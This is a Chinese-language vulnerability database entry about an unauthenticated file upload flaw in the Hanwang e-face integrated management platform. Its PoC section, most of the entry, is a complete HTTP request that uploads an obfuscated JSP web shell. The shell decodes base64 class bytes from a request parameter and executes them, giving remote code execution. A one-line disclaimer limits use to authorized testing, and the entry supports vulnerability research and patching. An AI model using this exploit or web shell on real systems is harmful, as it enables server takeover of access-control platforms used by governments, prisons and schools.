---
title: 汉王e脸通综合管理平台 /mobiMeetingApp/uploadMeetingFile.do 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 汉王
product: 汉王e脸通
published: '2025-10-10'
poc: Public
language: http
source: https://gobysec.net/updates#Hanwang
biupoc_url: https://poc.biu.life/ti/v62YKwKWCYM8EuAaM1bYEXlCSeChCfMYFlatuJ2V2BAIus-h1oKCALVamNq2CY5ekHwk91WfAVixhjWxdY1Z3hBXOX9cnEMZBgMz43K9aH2mdRaaY8frmxTgP2kG5vseb6I3mWseQMdAEZS_QXk
references:
- https://mrxn.net/jswz/hanvon-efacego-mobiMeetingApp-uploadMeetingFile-upload-rce.html
- https://cn-sec.com/archives/5001009.html
- https://www.zhousa.com/archives/86228.html
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/15
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0/page/2
- https://blog.csdn.net/murphysec/article/details/149058449
---

# 汉王e脸通综合管理平台 /mobiMeetingApp/uploadMeetingFile.do 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v62YKwKWCYM8EuAaM1bYEXlCSeChCfMYFlatuJ2V2BAIus-h1oKCALVamNq2CY5ekHwk91WfAVixhjWxdY1Z3hBXOX9cnEMZBgMz43K9aH2mdRaaY8frmxTgP2kG5vseb6I3mWseQMdAEZS_QXk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：汉王e脸通
- **收录日期**：2025-10-10
- **PoC 状态**：Public

## 描述

汉王e脸通综合管理平台是汉王公司研发的一款基于生物识别技术的智慧园区管理软件，集成了考勤管理、门禁管理、访客管理、巡更管理、消费管理、车控管理、梯控管理、人事管理等多个模块，广泛应用于政府、企业、监狱、学校、智慧社区等多个领域，实现无接触式快速通行，提升管理效率和安全性。其管理平台的&nbsp;mobiMeetingApp/uploadMeetingFile.do&nbsp;接口存在任意文件上传漏洞。攻击者可在无需认证的情况下，通过向该接口上传恶意文件，实现任意文件上传，进而可能导致远程代码执行或服务器被控制，严重威胁系统安全。

## PoC

```http
POST /manage/mobiMeetingApp/uploadMeetingFile.do HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 1597
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFfJZ4PlAZBixjELj
Token: xxxxxxxxxxxxxxxxx

------WebKitFormBoundaryFfJZ4PlAZBixjELj
Content-Disposition: form-data; name="file"; filename="info.jsp"
Content-Type: image/jpeg

<?xml version="1.0" encoding="UTF-8"?>
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2">
    <jsp:declaration>
        class U extends ClassLoader {
            U(ClassLoader c) {
                super(c);
            }
            public Class GnDlLQpR(byte[] b) {
                return super.defineClass(b, 0, b.length);
            }
        }

        public byte[] KWPXeYqY(String str) throws Exception {
            try {
                Class HnktBjpK = Class.forName("sun.misc.BASE64Decoder");
                return (byte[]) HnktBjpK.getMethod("decodeBuffer", String.class).invoke(HnktBjpK.newInstance(), str);
            } catch (Exception e) {
                Class HnktBjpK = Class.forName("java.util.Base64");
                Object cUASwQYK = HnktBjpK.getMethod("getDecoder").invoke(null);
                return (byte[]) cUASwQYK.getClass().getMethod("decode", String.class).invoke(cUASwQYK, str);
            }
        }
        Thread cT = Thread.currentThread();
        ClassLoader BfDrVfLM = cT.getContextClassLoader();
    </jsp:declaration>

    <jsp:scriptlet>
        String boWqnWUy = requ<![CDATA[est]]>.getParameter("asdowi243");
        if (boWqnWUy != null) {
            Class IFwYZevI = new U(BfDrVfLM).GnDlLQpR(KWPXeYqY(boWqnWUy));
            IFwYZevI.newInstance().equals(pageContext);
        }
    </jsp:scriptlet>
</jsp:root>

------WebKitFormBoundaryFfJZ4PlAZBixjELj--
```

独立文件：[`pocs/2025/2025_汉王e脸通综合管理平台-mobimeetingapp-uploadmeetingfile-do-文件上传漏洞.http`](../../pocs/2025/2025_汉王e脸通综合管理平台-mobimeetingapp-uploadmeetingfile-do-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Hanwang
- https://mrxn.net/jswz/hanvon-efacego-mobiMeetingApp-uploadMeetingFile-upload-rce.html
- https://cn-sec.com/archives/5001009.html
- https://www.zhousa.com/archives/86228.html
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/15
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0/page/2
- https://blog.csdn.net/murphysec/article/details/149058449
